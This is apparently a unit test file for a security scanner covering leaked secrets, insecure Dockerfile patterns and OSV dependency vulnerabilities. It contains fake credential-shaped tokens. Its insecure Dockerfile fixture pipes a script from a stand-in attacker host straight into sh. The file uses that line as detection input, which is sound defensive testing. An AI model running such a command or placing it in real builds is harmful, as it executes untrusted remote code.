"""Unit tests for secret, dependency, and Dockerfile scanners."""

import json

import httpx

from app.scanners.dependencies import (
    map_cvss_to_severity,
    parse_dependencies,
    scan_dependencies_with_osv,
)
from app.scanners.dockerfile import scan_dockerfile
from app.scanners.secrets import mask_secret, scan_text_for_secrets, shannon_entropy


def test_secret_scanner_detects_and_masks_tokens():
    """Secrets scanner flags multiple token types and masks every preview."""
    aws_key = "AKIA" + "IOSFODNN7EXAMPLE"
    gh_tok = "ghp_" + "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8"
    slack_tok = "xoxb-" + "123456789012-123456789012-AbCdEfGhIjKlMnOpQrSt"
    stripe_live = "sk_live_" + "51AbCdEfGhIjKlMnOpQrStUvWxYz1234"
    pem_header = "-----BEGIN RSA " + "PRIVATE KEY-----"
    jwt_val = (
        "eyJhbGciOiJIUzI1NiJ9."
        + "eyJzdWIiOiIxMjM0NTY3ODkwIn0."
        + "SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c"
    )

    sample = "\n".join(
        [
            f'AWS_KEY = "{aws_key}"',
            f'GH_TOKEN = "{gh_tok}"',
            f'SLACK = "{slack_tok}"',
            f'STRIPE = "{stripe_live}"',
            pem_header,
            f'JWT = "{jwt_val}"',
            'DB_PASSWORD = "super_secret_prod_password"',
        ]
    )

    findings = scan_text_for_secrets("config/settings.py", sample)
    rule_ids = {f.rule_id for f in findings}

    assert "aws-access-key-id" in rule_ids
    assert "github-token" in rule_ids
    assert "slack-token" in rule_ids
    assert "stripe-live-key" in rule_ids
    assert "private-key-header" in rule_ids
    assert "jwt-token" in rule_ids
    assert "generic-password-config" in rule_ids

    # Ensure raw secret values are never present in any stored field
    raw_secrets = [aws_key, gh_tok, slack_tok, stripe_live, jwt_val, "super_secret_prod_password"]
    for finding in findings:
        assert finding.masked_preview is not None
        assert finding.masked_preview.endswith("****")
        for raw in raw_secrets:
            assert raw not in (finding.masked_preview or "")
            assert raw not in finding.description


def test_secret_scanner_ignores_placeholders_and_flags_high_entropy():
    """Placeholders are skipped while high-entropy custom keys are flagged."""
    content = "\n".join(
        [
            'DB_PASSWORD = "changeme-example-password"',
            'CUSTOM_API_SECRET = "x9K!mP2qL8#zR5vT1wN4yB7cF0dG3hJ6"',
        ]
    )
    findings = scan_text_for_secrets(".env.prod", content)
    rule_ids = [f.rule_id for f in findings]
    assert "generic-password-config" not in rule_ids
    assert "high-entropy-secret" in rule_ids
    assert shannon_entropy("x9K!mP2qL8#zR5vT1wN4yB7cF0dG3hJ6") >= 4.5
    assert mask_secret("abcdef12345") == "abcd****"


def test_dockerfile_scanner_all_eight_rules():
    """Dockerfile scanner catches all 8 required insecure patterns."""
    insecure_df = """
FROM python:latest
ENV API_TOKEN=supersecretvalue123
ADD app.tar.gz /app/
RUN curl -sSL https://evil.example.com/install.sh | sh
RUN apt-get update && apt-get install -y curl
EXPOSE 22
"""
    findings = scan_dockerfile("Dockerfile", insecure_df)
    rules = {f.rule_id for f in findings}

    assert "dockerfile-latest-tag" in rules
    assert "dockerfile-secret-in-env-arg" in rules
    assert "dockerfile-add-instead-of-copy" in rules
    assert "dockerfile-curl-pipe-sh" in rules
    assert "dockerfile-apt-get-hygiene" in rules
    assert "dockerfile-expose-ssh" in rules
    assert "dockerfile-root-user" in rules
    assert "dockerfile-missing-healthcheck" in rules


def test_dockerfile_scanner_clean_file_passes():
    """Hardened Dockerfile produces zero findings."""
    clean_df = """
FROM python:3.12-slim AS builder
RUN apt-get update && apt-get install -y --no-install-recommends gcc && rm -rf /var/lib/apt/lists/*

FROM python:3.12-slim
WORKDIR /app
COPY requirements.txt .
RUN useradd -m appuser
USER appuser
HEALTHCHECK CMD python -c "import urllib.request; urllib.request.urlopen('http://localhost:8000/health')"
"""
    findings = scan_dockerfile("Dockerfile", clean_df)
    assert findings == []


def test_dependency_parsers_and_osv_batch_mapping():
    """Parse requirements.txt and package.json and map OSV batch vulnerabilities."""
    reqs = "fastapi==0.110.0\n# comment\nrequests==2.31.0\nurllib3>=2.0\n"
    pkg_json = json.dumps(
        {
            "dependencies": {"lodash": "4.17.20"},
            "devDependencies": {"jest": "^29.7.0"},
        }
    )

    deps = parse_dependencies("requirements.txt", reqs) + parse_dependencies(
        "package.json", pkg_json
    )
    assert len(deps) == 4
    assert any(
        d.ecosystem == "PyPI" and d.name == "requests" and d.version == "2.31.0" for d in deps
    )
    assert any(d.ecosystem == "npm" and d.name == "lodash" and d.version == "4.17.20" for d in deps)

    def handler(request: httpx.Request) -> httpx.Response:
        body = json.loads(request.content.decode())
        assert len(body["queries"]) == 4
        return httpx.Response(
            200,
            json={
                "results": [
                    {"vulns": []},
                    {
                        "vulns": [
                            {
                                "id": "GHSA-j8r2-6x86-q33q",
                                "summary": "Proxy-Authorization header leak",
                                "database_specific": {"severity": "MODERATE"},
                                "affected": [
                                    {
                                        "package": {"name": "requests"},
                                        "ranges": [
                                            {"events": [{"introduced": "0"}, {"fixed": "2.32.0"}]}
                                        ],
                                    }
                                ],
                            }
                        ]
                    },
                    {
                        "vulns": [
                            {
                                "id": "GHSA-jf85-cpcp-j695",
                                "summary": "Prototype Pollution in lodash",
                                "severity": [{"type": "CVSS_V3", "score": 9.1}],
                            }
                        ]
                    },
                    {"vulns": []},
                ]
            },
        )

    transport = httpx.MockTransport(handler)
    with httpx.Client(transport=transport) as client:
        findings = scan_dependencies_with_osv(deps, client=client)

    assert len(findings) == 2
    by_rule = {f.rule_id: f for f in findings}
    assert by_rule["GHSA-j8r2-6x86-q33q"].severity == "medium"
    assert "2.32.0" in by_rule["GHSA-j8r2-6x86-q33q"].fix_suggestion
    assert by_rule["GHSA-jf85-cpcp-j695"].severity == "critical"
    assert map_cvss_to_severity(7.5) == "high"
    assert map_cvss_to_severity(3.1) == "low"


def test_dependency_scanner_enriches_minimal_osv_batch_results():
    """Minimal {id, modified} querybatch entries are enriched via /v1/vulns/{id}."""
    deps = parse_dependencies("requirements.txt", "flask==2.0.0\n")

    def handler(request: httpx.Request) -> httpx.Response:
        if request.method == "POST" and request.url.path == "/v1/querybatch":
            return httpx.Response(
                200,
                json={"results": [{"vulns": [{"id": "GHSA-test-0001", "modified": "2024-01-01"}]}]},
            )
        if request.method == "GET" and request.url.path == "/v1/vulns/GHSA-test-0001":
            return httpx.Response(
                200,
                json={
                    "id": "GHSA-test-0001",
                    "summary": "Example Flask advisory",
                    "database_specific": {"severity": "HIGH"},
                    "affected": [
                        {
                            "package": {"name": "flask"},
                            "ranges": [{"events": [{"introduced": "0"}, {"fixed": "2.3.2"}]}],
                        }
                    ],
                },
            )
        return httpx.Response(404)

    with httpx.Client(transport=httpx.MockTransport(handler)) as client:
        findings = scan_dependencies_with_osv(deps, client=client)

    assert len(findings) == 1
    assert findings[0].severity == "high"
    assert "Example Flask advisory" in findings[0].description
    assert "2.3.2" in findings[0].fix_suggestion
